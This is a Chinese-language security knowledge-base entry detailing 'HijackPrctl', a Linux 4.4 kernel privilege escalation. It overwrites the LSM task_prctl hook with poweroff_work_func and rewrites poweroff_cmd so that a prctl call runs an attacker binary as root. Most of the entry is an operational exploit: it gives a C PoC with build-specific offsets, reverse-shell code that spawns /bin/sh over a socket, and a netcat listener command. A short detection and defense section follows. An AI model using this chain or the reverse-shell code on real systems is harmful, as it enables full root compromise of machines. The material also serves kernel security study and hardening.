---
id: binary-pwn-kernel-hijack-prctl-lsm-hook-poweroff-cmd-lpe
title: HijackPrctl：内核任意写把 LSM security_hook_heads.task_prctl 的 hook 指针改成 poweroff_work_func 并改写 .data 的 poweroff_cmd，prctl 触发 run_cmd→call_usermodehelper 以 root 执行
type: scenario
domain: binary
path: binary/pwn/kernel
technique: hijack-prctl-lsm-task-hook-poweroff-cmd-usermodehelper
tags:
- kernel
- linux-kernel
- pwn
- lsm
- security-hook
- prctl
- poweroff-cmd
- call-usermodehelper
- run-cmd
- arbitrary-write
- privilege-escalation
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1403
  verified_at: '2026-12-20T02:39:41+08:00'
  notes: 已对照原文核对：security_task_prctl 遍历 security_hook_heads.task_prctl 调 hp->hook.task_prctl、改 poweroff_work_func 与 .data 的 poweroff_cmd、run_cmd→call_usermodehelper、reboot_cmd 在 .rodata 不可写、mce_do_trigger 替代、int option 截断+SMAP 及 vdso 页掩码推 kernel base 与偏移（0xeb7df8/0xe4dfa0/0xa39c0）均与原文一致。PoC 为改写版，未实际运行。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-hijack-prctl-lsm-hook-poweroff-cmd-lpe/
draft: false
kb_aliases:
- HijackPrctl
- prctl hook 劫持提权
- security_task_prctl 劫持
- poweroff_cmd 提权
- poweroff_work_func 劫持
- task_prctl hook 覆写
- call_usermodehelper 提权
- run_cmd 触发 root 命令
- mce_do_trigger 替代
- LSM hook 函数指针覆写
---

## 一句话结论

`prctl` 系统调用在处理任何 option 之前先执行 `security_task_prctl(option, arg2..arg5)`，它遍历 `security_hook_heads.task_prctl` 链表并逐个调用 `hp->hook.task_prctl(option, arg2, arg3, arg4, arg5)`；这些 hook 函数指针位于内核 .data 可写区。拿到内核任意写与内核基址后，把该 hook 覆写为 `poweroff_work_func`（该函数不 dereference 入参指针，直接 `run_cmd(poweroff_cmd)`），再把 .data 中的全局字符串 `poweroff_cmd` 改写成攻击者二进制的绝对路径；随后调用一次 prctl 触发：`security_task_prctl → poweroff_work_func → run_cmd(poweroff_cmd) → argv_split + call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC)`，以内核 root 身份执行该程序（如反弹 shell 二进制）拿到 root。

## 原理

- **调用链与可写性**：`SYSCALL_DEFINE5(prctl, int option, ...)` 开头 `error = security_task_prctl(option, arg2, arg3, arg4, arg5);`；`security_task_prctl` 用 `list_for_each_entry(hp, &security_hook_heads.task_prctl, list)` 逐个调 `hp->hook.task_prctl(...)`。4.4 内核里 `security_hook_heads` 与编译期静态 `security_hook_list` 入口都在 .data（未做 ro_after_init 只读保护），任意写可直接改掉 hook 函数指针。
- **为什么不能把 hook 直接指向 call_usermodehelper**：hook 第一参是 `int option`，x86-64 上传参只保证低 32 位可控（高 32 位清零），4 字节地址落在用户态；内核开 SMAP 时解引用用户地址会 fault。且 `call_usermodehelper(path, argv, envp, wait)` 需要 4 个参数并要布置 argv 指针数组，直接挂 hook 并不合适。
- **为什么选 `poweroff_work_func`**：它（经内联的 `__orderly_poweroff`）最终调用 `run_cmd(poweroff_cmd)`；工作队列回调签名 `void (*)(struct work_struct *)` 的入参指针不会被解引用，因此 hook 传进来的任意 32 位 option 值都安全。对照：同族的 `reboot_work_func → run_cmd(reboot_cmd)` 中 `reboot_cmd` 字符串在 .rodata 不可写，弃用；`poweroff_cmd` 在 .data 可写。`run_cmd` 用 `argv_split(GFP_KERNEL, cmd, NULL)` 把字符串切成 argv，再 `call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC)` 以 root 执行用户空间程序；第一个参数必须是绝对路径（“ls” 要写成 “/bin/ls”），envp 固定 `HOME=/ PATH=/sbin:/bin:/usr/sbin:/usr/bin`。
- **其它 call_usermodehelper 调用点**（同样可在任意写后利用）：`mce_do_trigger` 调 `call_usermodehelper(mce_helper, mce_helper_argv, NULL, UMH_NO_WAIT)`，`mce_helper`/`mce_helper_argv` 均在 .data，可先写路径字符串与 argv 数组再触发（需要多写几个地址）；`tomoyo_load_policy`、`cgroup_release_agent` 需要额外结构，限制较多。
- **内核基址来源**：vdso 镜像页编译在内核映像里；用任意读在 0xffffffff80000000 起按 0x1000 扫出 vdso 页（页内含 “gettimeofday” 字符串，vmlinux 中 `__vdso_gettimeofday` 可见），本文该构建直接 `kernel_base = vdso_addr & 0xffffffffff000000`（vdso 0xffffffff81e04000 → base 0xffffffff81000000），再按 vmlinux 偏移算 `security_hook_heads.task_prctl` 中 hook 项位置、`poweroff_cmd`、`poweroff_work_func`。
- **SELinux 说明**：本文环境（x86_64 4.4 内核，非 Android）未关 SELinux 也能成功调用 call_usermodehelper；Android/SEAndroid 上该路径通常被阻止，需先禁用 SELinux 或另选收尾。
- **为什么能提权**：call_usermodehelper 以内核 root 凭据执行新进程，是内核正常机制，不依赖用户态权限位。

## 触发条件

- 已有内核任意写、任意读（用于扫描 vdso 得内核基址）原语；
- hook 链表所在内存可写：4.4 类旧内核成立；较新内核在 `security_hook_heads` 上用 `__ro_after_init`/只读映射（`CONFIG_SECURITY_WRITABLE_HOOKS` 关闭）后 hook 被只读保护，链断；内核启用 CFI 时函数指针替换会被检查；
- 已知目标内核 vmlinux 上三个偏移：`security_hook_heads.task_prctl` 对应 hook 项函数指针位置、`poweroff_cmd`、`poweroff_work_func`（或 `__orderly_poweroff`）；
- 攻击者二进制位于目标可访问路径并使用绝对路径（如根目录下的反弹 shell 程序）；
- 触发只需进程调用 `prctl(任意 option, ...)`；若 SELinux 处于 enforcing/SEAndroid，需先关闭。

## 利用步骤

1. 任意读扫描内核映像区（0xffffffff80000000 起 0x1000 步进，找 “gettimeofday” 字符串）定位 vdso 页，得出 kernel base（本例掩码 0xffffffffff000000）或从其它泄露得 base。
2. 由 base + 偏移算出 `poweroff_cmd`、`poweroff_work_func`、`hook_slot`（`security_hook_heads.task_prctl` 链表中 `hp->hook.task_prctl` 成员的地址；本构建为 kbase+0xeb7df8，`poweroff_cmd` kbase+0xe4dfa0，`poweroff_work_func` kbase+0xa39c0）。
3. 任意写把 `poweroff_cmd` 字符串改为攻击者程序绝对路径（写新串后在末尾补 '\0' 清残留）。
4. 任意写 8 字节把 `hook_slot` 置为 `poweroff_work_func`。
5. `fork()` 子进程调用 `prctl(任意值, ...)` 触发 `security_task_prctl → poweroff_work_func → run_cmd`；主进程 `system("nc -l -p 2333")` 接收反弹 shell。
6. 攻击者二进制中 `connect(127.0.0.1:2333); dup2×3; system("/bin/sh")`，监听端即拿到 uid=0 shell。

## PoC

```c
/* 1) 扫描内核映像找 vdso 页 -> kernel base（本例构建掩码到 0xffffffffff000000） */
u64 vdso_page = find_vdso_by_gettimeofday_string();   /* 0xffffffff80000000 起 0x1000 步进 */
u64 kbase = vdso_page & 0xffffffffff000000ULL;        /* 0xffffffff81000000 */

/* 2) 偏移按目标 vmlinux 重算（本例为 4.4.110 构建的实际值） */
u64 hook_slot          = kbase + 0xeb7df8;   /* hp->hook.task_prctl 函数指针字段 */
u64 poweroff_cmd_addr  = kbase + 0xe4dfa0;
u64 poweroff_work_func = kbase + 0xa39c0;

/* 3) 改写 .data 的 poweroff_cmd 字符串为攻击者程序绝对路径 */
char cmd[] = "/re_shell";
kwrite(poweroff_cmd_addr, cmd, sizeof(cmd));         /* 含结尾 NUL */
kwrite(poweroff_cmd_addr + sizeof(cmd) - 1, "\0", 1);

/* 4) 覆写 hook 函数指针为 poweroff_work_func */
kwrite(hook_slot, &poweroff_work_func, 8);

/* 5) 触发并接收反弹 shell */
if (fork() == 0) { prctl(0, 0, 0, 0, 0); _exit(0); }
system("nc -l -p 2333");
```

攻击者程序（被 call_usermodehelper 以 root 启动）：

```c
int s = socket(AF_INET, SOCK_STREAM, 0);
struct sockaddr_in a = { .sin_family = AF_INET, .sin_port = htons(2333),
                         .sin_addr.s_addr = inet_addr("127.0.0.1") };
while (connect(s, (void *)&a, sizeof(a)) == -1);
dup2(s, 0); dup2(s, 1); dup2(s, 2); system("/bin/sh");
```

## 变体与关联

- [[binary-pwn-kernel-ebpf-scalar-min-max-add-overflow-lsm-poweroff]]：eBPF verifier 链的同一收尾（LSM `task_prctl` hook → `poweroff_work_func` → `poweroff_cmd` → `call_usermodehelper`），主体是 verifier 漏洞。
- [[binary-pwn-kernel-stack-overflow-struct-function-pointer-run-cmd]]：结构体函数指针直接指向 `run_cmd` 并传命令串的简化变体（无需 hook）。
- 变体 1：hook 改指 `mce_do_trigger`，配合把 `mce_helper`/`mce_helper_argv`（.data）布置成路径与 argv 数组。
- 变体 2：字符串落点换成其它 `run_cmd` 调用者——`reboot_work_func` 的 `reboot_cmd` 在 .rodata 不可写；`tomoyo_load_policy`、`cgroup_release_agent` 需要额外结构。
- 变体 3：其它 LSM hook 亦可劫持，但 prctl 触发最直接、参数无副作用；直接 hook 到 call_usermodehelper 因 option 为 int 截断 + SMAP 不可行。
- 边界：`__ro_after_init`/只读 hook 表、CFI、SELinux enforcing 均可能阻断；内核基址需先拿到。

## 检测与防御

- 检测：`poweroff_cmd` 内容不再是 `/sbin/poweroff`；`security_hook_heads.task_prctl` 中 hook 指针指向 `poweroff_work_func` 等非 LSM 函数；异常 prctl 调用后出现 `call_usermodehelper` 启动的可疑进程（尤其带网络回连的短命进程）。
- 防御：修复入口任意写（如 krealloc ZERO_SIZE_PTR 检查、长度回绕校验）；把 LSM hook 表放只读段/`__ro_after_init` 并启用内核 CFI；启用 SELinux enforcing/Lockdown；限制非特权用户访问自定义驱动；审计 call_usermodehelper 调用源。
